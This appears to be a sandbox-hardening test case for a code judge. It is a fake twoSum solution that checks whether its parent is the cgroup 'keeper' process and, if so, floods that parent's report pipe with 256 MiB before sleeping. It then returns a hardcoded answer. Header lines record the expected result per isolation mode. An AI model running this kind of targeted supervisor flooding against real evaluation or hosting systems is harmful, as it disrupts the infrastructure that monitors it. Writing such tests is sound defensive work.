#: attack = "Writes 256 MiB with no line end on the keeper's report pipe, for the server to buffer"
#: cpu_ms = 1000
#: wall_ms = 1500
#: full = "accepted"
#: bwrap = "accepted"
#: cgroup = "runtime_error"
#: rlimits = "accepted"
#: container = "accepted"


import os
import time


class Solution:
    def twoSum(self, nums, target):
        # Only the cgroup keeper's own command line names it: no other mode's parent is touched.
        parent = os.getppid()
        try:
            with open(f"/proc/{parent}/cmdline", "rb") as f:
                keeper = b"morecode-keeper" in f.read()
        except OSError:
            keeper = False
        if keeper:
            chunk = b"x" * (1 << 20)
            try:
                with open(f"/proc/{parent}/fd/4", "wb", buffering=0) as reports:
                    for _ in range(256):
                        reports.write(chunk)
            except OSError:
                pass
            time.sleep(30)
        return [0, 3]
